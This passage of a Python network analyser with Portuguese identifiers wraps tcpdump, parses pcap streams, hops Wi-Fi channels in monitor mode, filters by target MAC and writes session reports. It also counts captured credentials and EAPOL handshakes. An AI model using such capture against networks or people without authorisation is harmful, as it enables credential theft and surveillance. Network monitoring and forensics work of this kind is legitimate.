            return [a for a in self.alertas if a["id"] > ident]


# =============================================================================
#  LEITURA DE PCAP (stream do tcpdump ou arquivo)
# =============================================================================


class LeitorPcap:
    def __init__(self, fluxo, espelho=None):
        self.f = fluxo
        self.espelho = espelho
        cab = self._ler(24)
        if len(cab) < 24:
            raise EOFError("fluxo pcap vazio")
        magic = cab[:4]
        if magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
            self.end = "<"
        elif magic in (b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
            self.end = ">"
        else:
            raise ValueError(f"Formato não é pcap clássico (magic={magic.hex()})")
        self.nano = magic in (b"\x4d\x3c\xb2\xa1", b"\xa1\xb2\x3c\x4d")
        _, _, _, _, self.snaplen, self.linktype = struct.unpack(self.end + "HHiIII", cab[4:])
        self.linktype &= 0x0FFFFFFF
        if self.espelho:
            self.espelho.write(cab)

    def _ler(self, n):
        buf = b""
        while len(buf) < n:
            parte = self.f.read(n - len(buf))
            if not parte:
                break
            buf += parte
        return buf

    def __iter__(self):
        while True:
            h = self._ler(16)
            if len(h) < 16:
                return
            s, frac, incl, orig = struct.unpack(self.end + "IIII", h)
            if incl > 262144 * 4:
                raise ValueError("registro pcap corrompido")
            dados = self._ler(incl)
            if len(dados) < incl:
                return
            self.cab_registro = h
            yield s + frac / (1e9 if self.nano else 1e6), dados, orig


# =============================================================================
#  GERENCIADOR DE CAPTURA (tcpdump em thread separada)
# =============================================================================


class GerenciadorCaptura:
    def __init__(self, analisador, pasta_base, log, console_pacotes=False):
        self.an = analisador
        self.base = Path(pasta_base)
        self.log = log
        self.console = console_pacotes
        self.estado = "parado"
        self.trava = threading.Lock()
        self.proc = None
        self.thread = None
        self.pasta = None
        self.info = {}
        self.erro = None
        self.stderr_linhas = collections.deque(maxlen=50)
        self.ouvindo = threading.Event()
        self.handler_log = None
        self.arqs = {}
        self.descartados = None
        self.timer = None
        self.porta_web = None  # porta da própria API, excluída da captura por padrão
        self.hop = None
        self.canal_fixado = None
        self.cache_hash = {}
        self.leitura_gravada = []

    # --------------------------------------------------------- utilidades
    @staticmethod
    def tcpdump_bin():
        return shutil.which("tcpdump") or next((c for c in ("/usr/sbin/tcpdump", "/usr/bin/tcpdump", "/sbin/tcpdump") if os.path.exists(c)), None)

    def _prefixo_priv(self):
        """Sem root: usa o tcpdump direto se tiver cap_net_raw (setcap); senão 'sudo -n'."""
        if not hasattr(os, "geteuid") or os.geteuid() == 0:
            return []

        tb = self.tcpdump_bin()

        # Tenta usar setcap (capacidades Linux)
        if tb and shutil.which("getcap"):
            try:
                caps = subprocess.run(["getcap", os.path.realpath(tb)], capture_output=True, text=True, timeout=3).stdout
                if "cap_net_raw" in caps:
                    return []
            except (OSError, subprocess.SubprocessError):
                pass

        # Fallback: tenta usar sudo -n (pode falhar se não configurado, mas deixa tentar)
        return ["sudo", "-n"] if shutil.which("sudo") else []

    def interfaces(self):
        nomes = []
        tb = self.tcpdump_bin()
        if tb:
            try:
                out = subprocess.run(self._prefixo_priv() + [tb, "-D"], capture_output=True, text=True, timeout=5).stdout
                for ln in out.splitlines():
                    m = re.match(r"\d+\.(\S+)\s*(.*)", ln)
                    if m:
                        nomes.append((m.group(1), m.group(2)))
            except (OSError, subprocess.SubprocessError):
                pass
        if not nomes:
            try:
                nomes = [(n, "") for n in sorted(os.listdir("/sys/class/net"))] + [("any", "(Pseudo-device)")]
            except OSError:
                nomes = [("any", ""), ("lo", "")]
        ips = collections.defaultdict(list)
        if shutil.which("ip"):
            try:
                for item in json.loads(subprocess.run(["ip", "-j", "addr"], capture_output=True, text=True, timeout=5).stdout or "[]"):
                    for a in item.get("addr_info", []):
                        ips[item["ifname"]].append(f"{a['local']}/{a['prefixlen']}")
            except (OSError, ValueError, subprocess.SubprocessError, KeyError):
                pass
        res = []
        for n, desc in nomes:
            mac = ""
            try:
                mac = Path(f"/sys/class/net/{n}/address").read_text().strip()
            except OSError:
                pass
            ativo = "Up" in desc or "Running" in desc or n == "any"
            try:
                ativo = ativo or Path(f"/sys/class/net/{n}/operstate").read_text().strip() in ("up", "unknown")
            except OSError:
                pass
            res.append({"nome": n, "descricao": desc, "mac": mac, "ips": ips.get(n, []), "ativa": ativo})
        return res

    def _ativa(self):
        return self.estado in ("capturando", "iniciando")

    @staticmethod
    def _intervalo_hop(v):
        try:
            v = float(v if v not in (None, "") else 0.4)
        except (TypeError, ValueError):
            raise ValueError("Intervalo do hop inválido")
        return round(min(5.0, max(0.2, v)), 2)

    @staticmethod
    def _canais_hop(nome, banda):
        i = _wifi_iface(nome)
        if i["tipo"] != "monitor":
            raise ValueError(f"A varredura de canais exige {nome} em modo monitor")
        if banda not in ("2.4", "5", "ambas"):
            raise ValueError("banda do hop deve ser 2.4, 5 ou ambas")
        canais = [c["canal"] for c in i["canais"] if not c["desativado"] and (banda == "ambas" or banda == c["banda"])]
        if not canais:
            raise ValueError(f"Nenhum canal suportado pela placa {nome} na banda {banda}")
        return canais

    def iniciar_hop(self, nome, banda="ambas", intervalo=0.4):
        if not self._ativa() or self.info.get("interface") != nome:
            raise RuntimeError("A varredura de canais roda junto com a escuta: inicie a escuta nesta placa em modo monitor")
        canais, intervalo = self._canais_hop(nome, banda), self._intervalo_hop(intervalo)
        self.parar_hop()
        self.hop = SaltadorCanal(nome, canais, intervalo, self._prefixo_priv(), self.log, self._ativa).iniciar()
        self.log.info(f"Varredura de canais ligada em {nome}: {canais} a cada {intervalo} s", extra=L("CANAL"))
        return self.hop.estado()

    def parar_hop(self):
        h, self.hop = self.hop, None
        if h:
            h.parar()
            self.log.info(f"Varredura de canais parada ({h.saltos} trocas)", extra=L("CANAL"))

    def hop_estado(self):
        return self.hop.estado() if self.hop else None

    def _validar_bpf(self, iface, bpf):
        tb = self.tcpdump_bin()
        r = subprocess.run(self._prefixo_priv() + [tb, "-d", "-i", iface, "--", bpf], capture_output=True, text=True, timeout=8)
        if r.returncode != 0:
            msg = (r.stderr.strip().splitlines() or ["erro desconhecido"])[-1]
            raise ValueError(f"Filtro BPF inválido: {msg}")

    # --------------------------------------------------------- iniciar
    def iniciar(self, interface="any", filtro_bpf="", snaplen=65535, limite=0, duracao=0, incluir_proprio=False,
                canal=None, hop=True, hop_banda="ambas", hop_intervalo=0.4):
        with self.trava:
            if self.estado in ("capturando", "iniciando"):
                raise RuntimeError("Já existe uma captura em andamento")
            tb = self.tcpdump_bin()
            if not tb:
                raise RuntimeError("tcpdump não encontrado. Instale com: sudo apt install tcpdump")
            validas = {i["nome"] for i in self.interfaces()}
            if not re.fullmatch(r"[A-Za-z0-9_.:@\-]{1,32}", interface or "") or (validas and interface not in validas):
                raise ValueError(f"Interface inválida: {interface!r}. Disponíveis: {', '.join(sorted(validas))}")
            filtro_bpf = (filtro_bpf or "").strip()
            if len(filtro_bpf) > 1000:
                raise ValueError("Filtro BPF muito longo")
            if filtro_bpf:
                self._validar_bpf(interface, filtro_bpf)
            mon = _iface_monitor(interface)
            canais_hop = self._canais_hop(interface, hop_banda) if hop else None
            if hop:
                hop_intervalo = self._intervalo_hop(hop_intervalo)
            canal_ok = None
            if mon and canal not in (None, "") and not hop:
                canal_ok = aplicar_canal(interface, canal, self._prefixo_priv())
                self.log.info(f"Canal {canal_ok['canal']} ({canal_ok.get('freq')} MHz) aplicado e confirmado em {interface} antes da escuta", extra=L("CANAL"))
            elif canal not in (None, "") and not mon:
                self.log.info(f"Canal {canal} ignorado: {interface} não está em modo monitor", extra=L("CANAL"))
            alvo = sorted(self.an.alvo)
            alvo_bpf = ""
            if alvo and interface != "any":
                expr = " or ".join(f"{'wlan' if mon else 'ether'} host {m}" for m in alvo)
                try:
                    self._validar_bpf(interface, expr)
                    alvo_bpf = expr
                except (ValueError, OSError, subprocess.SubprocessError) as e:
                    self.log.warning(f"Filtro de kernel do alvo indisponível nesta interface ({e}); usando só o portão por software", extra=L("ALVO"))
            excl = f"not tcp port {int(self.porta_web)}" if self.porta_web and not incluir_proprio and not mon else ""
            partes = [x for x in (filtro_bpf, alvo_bpf, excl) if x]
            bpf_efetivo = partes[0] if len(partes) == 1 else " and ".join(f"({x})" for x in partes)
            snaplen = max(64, min(int(snaplen or 65535), 262144))
            self.estado = "iniciando"
            self.erro = None
            self.leitura_gravada = []
            self.canal_fixado = None
            self.an.reset()
            carimbo = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
            self.pasta = self.base / f"{PREFIXO_SESSAO}{carimbo}_{interface}"
            self.pasta.mkdir(parents=True, exist_ok=True)
            self._abrir_arquivos(interface, filtro_bpf)
            cmd = self._prefixo_priv() + [tb, "-i", interface, "-n", "-U", "--immediate-mode",
                                          "-s", str(snaplen), "-w", "-"]
            if limite:
                cmd += ["-c", str(int(limite))]
            if bpf_efetivo:
                cmd += ["--", bpf_efetivo]
            self.info = {"interface": interface, "filtro_bpf": filtro_bpf, "filtro_bpf_efetivo": bpf_efetivo,
                         "incluir_proprio_trafego": bool(incluir_proprio), "snaplen": snaplen,
                         "limite": int(limite or 0), "duracao": int(duracao or 0), "comando": " ".join(cmd),
                         "inicio": agora_iso(), "inicio_ts": time.time(), "pasta": str(self.pasta),
                         "monitor": mon, "canal_inicial": canal_ok["canal"] if canal_ok else None,
                         "alvo_mac_inicio": alvo, "alvo_filtro_kernel": alvo_bpf or ("somente software" if alvo else "")}
            self.log.info(f"Iniciando captura: {' '.join(cmd)}", extra=L("CAPTURA"))
            self.ouvindo.clear()
            self.stderr_linhas.clear()
            self.descartados = None
            try:
                self.proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, bufsize=0)
            except OSError as e:
                self.estado = "erro"
                self._fechar_arquivos()
                raise RuntimeError(f"Falha ao executar tcpdump: {e}")
            threading.Thread(target=self._ler_stderr, daemon=True, name="tcpdump-stderr").start()
            self.thread = threading.Thread(target=self._ler_pacotes, daemon=True, name="captura")
            self.thread.start()
        ok = self.ouvindo.wait(4)
        if self.proc.poll() is not None and not ok:
            erro = " | ".join(self.stderr_linhas) or f"tcpdump saiu com código {self.proc.returncode}"
            if "permission" in erro.lower() or "operation not permitted" in erro.lower() or "sudo" in erro.lower():
                tb = self.tcpdump_bin()
                hint = ""
                if tb:
                    hint = f"\n\nSOLUÇÃO (escolha uma):\n1. Dar capacidades (RECOMENDADO): sudo setcap cap_net_raw,cap_net_admin=eip {tb}\n2. Executar servidor com sudo: sudo python3 analisador_escuta_server.py"
                else:
                    hint = "\n\nSOLUÇÃO: Instale tcpdump com: sudo apt install tcpdump"
                erro += hint
            self.estado = "erro"
            self.erro = erro
            self.log.error(f"Captura falhou: {erro}", extra=L("CAPTURA"))
            self._finalizar()
            raise RuntimeError(erro)
        self.estado = "capturando"
        if hop:
            self.hop = SaltadorCanal(interface, canais_hop, hop_intervalo, self._prefixo_priv(), self.log, self._ativa).iniciar()
            self.log.info(f"Varredura de canais ligada em {interface}: {canais_hop} a cada {hop_intervalo} s", extra=L("CANAL"))
        self.log.info(f"Captura ATIVA em '{interface}' | BPF efetivo: '{bpf_efetivo or '(nenhum)'}' | pasta: {self.pasta}", extra=L("CAPTURA"))
        if duracao:
            self.timer = threading.Timer(float(duracao), lambda: self.parar("duração atingida"))
            self.timer.daemon = True
            self.timer.start()
        return self.status()

    def _abrir_arquivos(self, iface, bpf):
        self.arqs = {
            "pcap": open(self.pasta / "captura.pcap", "wb"),
            "legivel": open(self.pasta / "pacotes.log", "w", encoding="utf-8"),
            "jsonl": open(self.pasta / "pacotes.jsonl", "w", encoding="utf-8"),
        }
        self.arqs["legivel"].write(
            f"# {NOME_APP} v{VERSAO} — log legível de pacotes\n"
            f"# Interface: {iface} | Filtro BPF: {bpf or '(nenhum)'} | Início: {agora_iso()}\n"
            "# Formato: Timestamp | #ID | Protocolo | IP_SRC → IP_DST | Porta_SRC → Porta_DST | Flags | Tamanho | Info | Payload\n"
            + "#" + "-" * 150 + "\n")
        self.handler_log = logging.FileHandler(self.pasta / "captura.log", encoding="utf-8")
        self.handler_log.setFormatter(FORMATO_LOG)
        self.handler_log.addFilter(FiltroCategoria())
        self.handler_log.setLevel(logging.DEBUG)
        self.log.addHandler(self.handler_log)

    def _fechar_arquivos(self):
        for f in self.arqs.values():
            try:
                f.close()
            except OSError:
                pass
        self.arqs = {}
        if self.handler_log:
            self.log.removeHandler(self.handler_log)
            self.handler_log.close()
            self.handler_log = None

    def _ler_stderr(self):
        proc = self.proc
        for ln in iter(proc.stderr.readline, b""):
            txt = ln.decode("utf-8", "replace").strip().removeprefix("tcpdump: ")
            if not txt:
                continue
            self.stderr_linhas.append(txt)
            if "listening on" in txt:
                self.ouvindo.set()
                self.log.info(f"tcpdump: {txt}", extra=L("TCPDUMP"))
            else:
                m = re.match(r"(\d+) packets dropped by kernel", txt)
                if m:
                    self.descartados = int(m.group(1))
                self.log.info(f"tcpdump: {txt}", extra=L("TCPDUMP"))

    @staticmethod
    def linha_legivel(p):
        r = p["resumo"]
        portas = f"{r['porta_src']} → {r['porta_dst']}" if r.get("porta_src") is not None else "-"
        return (f"{p['timestamp']} | #{p['id']:06d} | {p['protocolo']:<9} | {r.get('ip_src') or '-'} → {r.get('ip_dst') or '-'} | "
                f"{portas} | {r.get('flags') or '-'} | {p['tamanho']} B | {r.get('info') or ''} | "
                f"payload=\"{(r.get('payload') or '')[:64]}\"" + (f" | ALERTA: {', '.join(p['alertas'])}" if p["alertas"] else ""))

    def _ler_pacotes(self):
        ultimo_flush = time.time()
        try:
            leitor = LeitorPcap(self.proc.stdout, self.arqs.get("pcap"))
            self.info["linktype"] = leitor.linktype
            self.info["linktype_nome"] = LINKTYPES.get(leitor.linktype, str(leitor.linktype))
            self.log.info(f"Linktype {leitor.linktype} ({self.info['linktype_nome']}), snaplen {leitor.snaplen}", extra=L("CAPTURA"))
            for ts, dados, orig in leitor:
                if self.estado != "capturando":
                    break
                p, alertas = self.an.processar(dados, leitor.linktype, ts, orig)
                if p is None:
                    continue
                linha = self.linha_legivel(p)
                arqs = self.arqs
                if arqs:
                    arqs["pcap"].write(leitor.cab_registro + dados)
                    arqs["legivel"].write(linha + "\n")
                    arqs["jsonl"].write(json.dumps(Analisador.publico(p), ensure_ascii=False, default=str) + "\n")
                if self.console:
                    print(linha, flush=True)
                for a in alertas:
                    self.log.warning(f"[{a['severidade']}] {a['tipo']}: {a['mensagem']} (pacote #{a['pacote_id']})", extra=L("ALERTA"))
                if time.time() - ultimo_flush > 0.5 and arqs:
                    for f in arqs.values():
                        f.flush()
                    ultimo_flush = time.time()
        except EOFError:
            pass
        except (ValueError, OSError) as e:
            self.erro = str(e)
            self.log.error(f"Erro lendo fluxo pcap: {e}", extra=L("CAPTURA"))
        finally:
            if self.estado == "capturando":
                threading.Thread(target=self.parar, args=("tcpdump encerrou",), daemon=True).start()

    # --------------------------------------------------------- parar
    def parar(self, motivo="solicitado pelo usuário"):
        with self.trava:
            if self.estado not in ("capturando", "iniciando"):
                return self.status()
            self.estado = "parando"
        if self.timer:
            self.timer.cancel()
            self.timer = None
        self.log.info(f"Parando captura ({motivo})...", extra=L("CAPTURA"))
        self._finalizar()
        st = self.status()
        self.log.info(f"Captura finalizada: {st['pacotes']} pacotes, {st['bytes']} bytes, arquivos em {self.pasta}", extra=L("CAPTURA"))
        return st

    def _finalizar(self):
        self.parar_hop()
        proc = self.proc
        if proc and proc.poll() is None:
            try:
                proc.send_signal(signal.SIGINT)
                proc.wait(timeout=3)
            except (subprocess.TimeoutExpired, OSError):
                proc.kill()
        if self.thread and self.thread is not threading.current_thread():
            self.thread.join(timeout=5)
        time.sleep(0.2)  # deixa o stderr registrar as estatísticas do kernel
        gravar = bool(self.pasta and self.arqs)
        if gravar:
            try:
                st = self.an.estatisticas(top=25)
                st["captura"] = {k: v for k, v in self.info.items() if k != "inicio_ts"}
                st["captura"]["fim"] = agora_iso()
                st["captura"]["descartados_kernel"] = self.descartados
                (self.pasta / "estatisticas.json").write_text(json.dumps(st, ensure_ascii=False, indent=2, default=str), encoding="utf-8")
                (self.pasta / "alertas.json").write_text(json.dumps(self.an.alertas, ensure_ascii=False, indent=2, default=str), encoding="utf-8")
                (self.pasta / "resumo.txt").write_text(relatorio_texto(self.an, self.info, detalhado=False), encoding="utf-8")
            except OSError as e:
                self.log.error(f"Falha ao gravar resumo: {e}", extra=L("CAPTURA"))
        self._fechar_arquivos()
        self.info["fim"] = agora_iso()
        if gravar:
            self.gravar_leitura_final()
        if self.pasta:
            ajustar_dono(self.pasta)
        with self.trava:
            self.estado = "erro" if self.erro and self.estado == "erro" else "parado"

    def status(self):
        st = self.an.stats
        ini = self.info.get("inicio_ts")
        dur = (time.time() - ini) if (ini and self.estado == "capturando") else ((st.ultimo - st.inicio) if st.inicio else 0)
        return {"estado": self.estado, "erro": self.erro, "pacotes": st.total, "bytes": st.bytes,
                "duracao_s": round(dur, 1), "pasta": str(self.pasta) if self.pasta else None,
                "descartados_kernel": self.descartados, "alertas": len(self.an.alertas),
                "ultimo_id": self.an.prox_id - 1, "leitura_gravada": self.leitura_gravada,
                "alvo_mac": sorted(self.an.alvo), "descartados_por_alvo": self.an.descartados_alvo,
                "hop": self.hop_estado(), "canal_atual": self.hop.canal if self.hop else (self.canal_fixado or self.info.get("canal_inicial")),
                "radio_freq_mhz": self.an.radio[0] if time.time() - self.an.radio[1] < 10 else None,
                **{k: v for k, v in self.info.items() if k not in ("inicio_ts", "pasta")}}

    # --------------------------------------------------------- offline
    def pcap_atual(self):
        if self.info.get("arquivo_pcap"):
            return Path(self.info["arquivo_pcap"])
        return (self.pasta / "captura.pcap") if self.pasta else None

    def leitura_final(self, finalizada=None):
        if finalizada is None:
            finalizada = self.estado not in ("capturando", "iniciando", "parando")
        return montar_leitura(self.an, self.info, self.pasta, self.pcap_atual(), self.estado,
                              self.descartados, finalizada, self.cache_hash)

    def gravar_leitura_final(self, pasta=None):
        pasta = Path(pasta or self.pasta)
        try:
            d = self.leitura_final(finalizada=True)
            conteudos = (json.dumps(d, ensure_ascii=False, indent=2, default=str), leitura_texto(d), leitura_csv(d))
            salvos = []
            for nome, txt in zip(ARQS_LEITURA, conteudos):
                (pasta / nome).write_text(txt, encoding="utf-8")
                ajustar_dono(pasta / nome)
                salvos.append(str(pasta / nome))
            self.leitura_gravada = salvos
            self.log.info(f"LEITURA FINAL gravada em {pasta} (SHA-256 pcap: {d['custodia']['sha256'] or '-'})", extra=L("LEITURA"))
            return salvos
        except OSError as e:
            self.log.error(f"Falha ao gravar a leitura final: {e}", extra=L("LEITURA"))
            return []

    def analisar_arquivo(self, caminho, gravar=True):
        caminho = Path(caminho)
        with self.trava:
            if self.estado in ("capturando", "iniciando"):
                raise RuntimeError("Pare a captura atual antes de abrir um arquivo")
        self.an.reset()
        with open(caminho, "rb") as f:
            magic = f.read(4)
        if magic == b"\x0a\x0d\x0d\x0a":  # pcapng -> converte via tcpdump
            tb = self.tcpdump_bin()
            if not tb:
                raise RuntimeError("Arquivo pcapng requer tcpdump para conversão")
            proc = subprocess.Popen([tb, "-r", str(caminho), "-w", "-"], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
            fluxo = proc.stdout
        else:
            proc, fluxo = None, open(caminho, "rb")
        try:
            leitor = LeitorPcap(fluxo)
            for ts, dados, orig in leitor:
                self.an.processar(dados, leitor.linktype, ts, orig)
        finally:
            fluxo.close()
            if proc:
                proc.wait()
        self.info = {"interface": f"arquivo:{caminho.name}", "filtro_bpf": "", "inicio": agora_iso(),
                     "linktype": leitor.linktype, "linktype_nome": LINKTYPES.get(leitor.linktype, "?"),
                     "pasta": str(caminho.parent), "arquivo_pcap": str(caminho.resolve())}
        self.pasta = caminho.parent
        self.leitura_gravada = []
        self.descartados = None
        if self.an.alvo:
            self.info.update({"alvo_mac_inicio": sorted(self.an.alvo), "alvo_filtro_kernel": "somente software"})
        self.log.info(f"Arquivo {caminho} analisado: {self.an.stats.total} pacotes", extra=L("ARQUIVO"))
        if gravar:
            self.gravar_leitura_final()
        return self.status()

    def sessoes(self):
        out = []
        if self.base.exists():
            for d in sorted(self.base.glob(PREFIXO_SESSAO + "*"), reverse=True):
                pc = d / "captura.pcap"
                if d.is_dir() and pc.exists():
                    out.append({"nome": d.name, "pasta": str(d), "tamanho_pcap": pc.stat().st_size,
                                "modificado": datetime.fromtimestamp(pc.stat().st_mtime).strftime("%Y-%m-%d %H:%M:%S")})
        return out[:100]


# =============================================================================
#  EXPORTAÇÃO E RELATÓRIOS
# =============================================================================

COLUNAS_CSV = ["id", "timestamp", "protocolo", "ip_src", "ip_dst", "porta_src", "porta_dst", "flags",
               "tamanho", "ttl", "mac_src", "mac_dst", "camada2", "camada3", "camada4", "camada7",
               "info", "alertas", "payload_ascii"]


def exportar_csv(pacotes):
    buf = io.StringIO()
    w = csv.writer(buf, quoting=csv.QUOTE_MINIMAL)
    w.writerow(COLUNAS_CSV)
    for p in pacotes:
        r, c = p["resumo"], p["camadas"]
        w.writerow([p["id"], p["timestamp"], p["protocolo"], r.get("ip_src"), r.get("ip_dst"), r.get("porta_src"),
                    r.get("porta_dst"), r.get("flags"), p["tamanho"], r.get("ttl"), r.get("mac_src"), r.get("mac_dst"),
                    c.get("l2", {}).get("protocolo", ""), c.get("l3", {}).get("protocolo", ""),
                    c.get("l4", {}).get("protocolo", ""), c.get("l7", {}).get("protocolo", ""),
                    r.get("info"), ";".join(p["alertas"]), r.get("payload")])
    return "﻿" + buf.getvalue()  # BOM -> abre certo no LibreOffice/Excel


def exportar_json(an, info, pacotes):
    return {
        "metadados": {"ferramenta": f"{NOME_APP} v{VERSAO}", "gerado_em": agora_iso(),
                      "host": socket.gethostname(), "captura": {k: v for k, v in info.items() if k != "inicio_ts"},
                      "total_exportado": len(pacotes),
                      "observacao": "Campo 'hex' = bytes brutos do quadro; camadas l2/l3/l4/l7 com offset/tamanho para mapear no hex."},
        "estatisticas": an.estatisticas(top=15),
        "alertas": an.alertas,
        "pacotes": pacotes,
    }


def _tabela(linhas, cab):
    larg = [max(len(str(x)) for x in col) for col in zip(cab, *linhas)] if linhas else [len(c) for c in cab]
    larg = [min(w, 60) for w in larg]
    fmt = lambda row: " | ".join(str(v)[:w].ljust(w) for v, w in zip(row, larg))
    sep = "-+-".join("-" * w for w in larg)
    return "\n".join([fmt(cab), sep] + [fmt(r) for r in linhas])


def relatorio_texto(an, info, detalhado=True, max_exemplos=4):
    st = an.estatisticas(top=10)
    T = lambda k: st["top"].get(k, [])
    out = []
    bar = "=" * 110
    out += [bar, f"  {NOME_APP.upper()} v{VERSAO} — RELATÓRIO DE ANÁLISE", bar,
            f"Gerado em         : {agora_iso()}",
            f"Interface         : {info.get('interface')}   (linktype {info.get('linktype')} - {info.get('linktype_nome', '')})",
            f"Filtro BPF        : {info.get('filtro_bpf') or '(nenhum)'}   (efetivo: {info.get('filtro_bpf_efetivo') or info.get('filtro_bpf') or '(nenhum)'})",
            f"Comando tcpdump   : {info.get('comando', '-')}",
            f"Pasta da sessão   : {info.get('pasta')}", ""]
    out += ["[1] RESUMO ESTATÍSTICO", "-" * 110,
            f"Total de pacotes      : {st['total_pacotes']}",
            f"Total de bytes        : {st['total_bytes']}",
            f"Duração               : {st['duracao_s']} s  (início {st['inicio']} / fim {st['fim']})",
            f"Taxa média            : {st['pps_medio']} pkt/s  |  {st['bps_medio']} bit/s",
            f"Protocolos detectados : {st['protocolos_detectados']}  → {', '.join(st['lista_protocolos'])}",
            f"IPs únicos            : {st['ips_unicos']}",
            f"Portas únicas         : {st['portas_unicas']}",
            f"MACs únicos           : {st['macs_unicos']}",
            f"Alertas de segurança  : {st.get('total_alertas', 0)}  {st.get('alertas_por_severidade', {})}", ""]
    for titulo, chave in (("Protocolos (camada mais alta)", "protocolos"), ("Transporte (L4)", "transporte"),
                          ("Top IPs de origem", "ip_origem"), ("Top IPs de destino", "ip_destino"),
                          ("Top portas de destino", "portas_destino"), ("Flags TCP", "flags_tcp"),
                          ("Domínios DNS consultados", "dns_dominios"), ("Hosts HTTP", "http_hosts"),
                          ("TLS SNI", "tls_sni"), ("Distribuição de TTL", "ttl"), ("Tamanhos de quadro", "tamanhos")):
        dados = T(chave)
        if not dados:
            continue
        mx = max(v for _, v in dados) or 1
        out.append(f"  {titulo}:")
        for k, v in dados:
            rot = f"{k} ({servico(int(k))})" if chave == "portas_destino" and k.isdigit() and servico(int(k)) else k
            out.append(f"    {rot[:42]:<42} {v:>6}  {'█' * max(1, round(28 * v / mx))}")
        out.append("")
    if st.get("conversas"):
        out += ["  Conversas IP (por bytes):",
                _tabela([[c["a"], c["b"], c["pacotes"], c["bytes"]] for c in st["conversas"]], ["Endpoint A", "Endpoint B", "Pacotes", "Bytes"]), ""]
    if st.get("streams_tcp"):
        out += ["  Streams TCP:",
                _tabela([[s["id"], s["cliente"], s["servidor"], s["pacotes"], s["bytes"], s["estado"], s["l7"] or "-", s["duracao_s"]]
                         for s in st["streams_tcp"]], ["#", "Cliente", "Servidor", "Pkts", "Bytes", "Estado", "L7", "Dur(s)"]), ""]
    if st.get("tabela_arp"):
        out += ["  Tabela ARP observada:",
                _tabela([[a["ip"], a["mac"], a["fabricante"], "SIM" if a["conflito"] else "-"] for a in st["tabela_arp"]],
                        ["IP", "MAC", "Fabricante", "Conflito"]), ""]
    with an.trava:
        pacotes = list(an.pacotes)
    out += ["[2] PACOTES CAPTURADOS (Timestamp | Protocolo | IP_SRC → IP_DST | Porta_SRC → Porta_DST | Flags | Payload)", "-" * 110]
    linhas = []
    for p in pacotes[:400]:
        r = p["resumo"]
        linhas.append([p["id"], p["timestamp"][11:], p["protocolo"], f"{r.get('ip_src') or '-'} → {r.get('ip_dst') or '-'}",
                       f"{r['porta_src']} → {r['porta_dst']}" if r.get("porta_src") is not None else "-",
                       r.get("flags") or "-", p["tamanho"], (r.get("info") or "")[:58]])
    out.append(_tabela(linhas, ["#", "Hora", "Protocolo", "IP_SRC → IP_DST", "Porta_SRC → Porta_DST", "Flags", "Tam", "Info"]))
    if len(pacotes) > 400:
        out.append(f"... (+{len(pacotes) - 400} pacotes; veja pacotes.log / exportação)")
    out.append("")
    if an.alertas:
        out += ["[3] ALERTAS DE SEGURANÇA", "-" * 110]
        for a in an.alertas:
            out.append(f"  {a['timestamp']} [{a['severidade']:<5}] {a['tipo']} (pacote #{a['pacote_id']}, MITRE {a['mitre_attack'] or '-'})")
            out.append(f"      {a['mensagem']}")
        out.append("")
    if detalhado:
        out += ["[4] ANÁLISE PROFUNDA POR CAMADA (exemplos reais de cada protocolo)", "-" * 110]
        vistos = collections.Counter()
        for p in pacotes:
            chave = p["protocolo"]
            if vistos[chave] >= (2 if chave in ("HTTP", "DNS") else 1) or sum(vistos.values()) >= 18 * max_exemplos:
                continue
            vistos[chave] += 1
            out.append(detalhe_pacote_texto(p))
    out.append(bar)
    return "\n".join(out)


def detalhe_pacote_texto(p):
    out = [f"\n>>> Pacote #{p['id']}  |  {p['timestamp']}  |  {p['protocolo']}  |  {p['tamanho']} bytes no fio, {p['capturado']} capturados",
           f"    Resumo: {p['resumo'].get('info')}"]
    nomes = {"l2": "L2 ENLACE (MAC)", "l3": "L3 REDE (IP)", "l4": "L4 TRANSPORTE", "l7": "L7 APLICAÇÃO"}
    for k in ("l2", "l3", "l4", "l7"):
        cam = p["camadas"].get(k)
        if not cam:
            continue
        out.append(f"    ├─ {nomes[k]}: {cam['protocolo']}  [bytes {cam['offset']}..{cam['offset'] + cam['tamanho'] - 1}]")
        for ck, cv in cam["campos"].items():
            if isinstance(cv, (list, dict)):
                cv = json.dumps(cv, ensure_ascii=False, default=str)
            out.append(f"    │    {ck:<24}: {str(cv)[:150]}")
    if p["alertas"]:
        out.append(f"    ├─ ALERTAS: {', '.join(p['alertas'])}")
    out.append("    └─ HEX / ASCII:")
    out += ["       " + ln for ln in hexdump(p["_raw"], limite=256).splitlines()]
    return "\n".join(out)


# =============================================================================
#  LEITURA FINAL (resultado limpo da sessão: JSON / TXT / CSV)
# =============================================================================

ARQS_LEITURA = ("leitura_final.json", "leitura_final.txt", "leitura_final.csv")
ROTULOS_CONTADORES = {
    "pacotes": "Pacotes", "bytes": "Bytes", "protocolos": "Protocolos", "ips_unicos": "IPs únicos", "macs": "MACs",
    "conversas_ip": "Conversas IP", "dns_nomes": "Nomes DNS", "http_requisicoes": "Requisições HTTP", "tls_sni": "SNI TLS",
    "banners": "Banners", "dhcp_clientes": "Clientes DHCP", "wifi_redes": "Redes Wi-Fi", "wifi_probes": "Estações (probe)",
    "eapol_handshakes": "Handshakes EAPOL", "eapol_completos": "EAPOL completos", "credenciais": "Credenciais", "alertas": "Alertas",
}


def _hash_arquivo(caminho):
    sha, md5 = hashlib.sha256(), hashlib.md5(usedforsecurity=False)
    with open(caminho, "rb") as f:
        for bloco in iter(lambda: f.read(1 << 20), b""):
            sha.update(bloco)
            md5.update(bloco)
    return sha.hexdigest(), md5.hexdigest()


def montar_leitura(an, info, pasta, pcap, estado, descartados, finalizada, cache_hash=None):
    with an.trava:
        st, c = an.stats, an.stats.c
        col = json.loads(json.dumps(an.coletor.para_dict(), ensure_ascii=False, default=str))
        alertas = [dict(a) for a in an.alertas]
        creds = [dict(x) for x in an.detector.credenciais]
        macs = c["macs"].most_common(30)
        fabs = collections.Counter(fabricante(m) for m in c["macs"]).most_common(20)
        convs = sorted(st.conversas.items(), key=lambda kv: -kv[1][1])[:30]
        protos, transp, rede = c["protocolos"].most_common(), c["transporte"].most_common(), c["rede"].most_common()
        portas = c["portas_destino"].most_common(30)
        total, nbytes, ini, ult = st.total, st.bytes, st.inicio, st.ultimo
        ips_unicos = len(c["ips"])
        alvo, desc_alvo = sorted(an.alvo), an.descartados_alvo
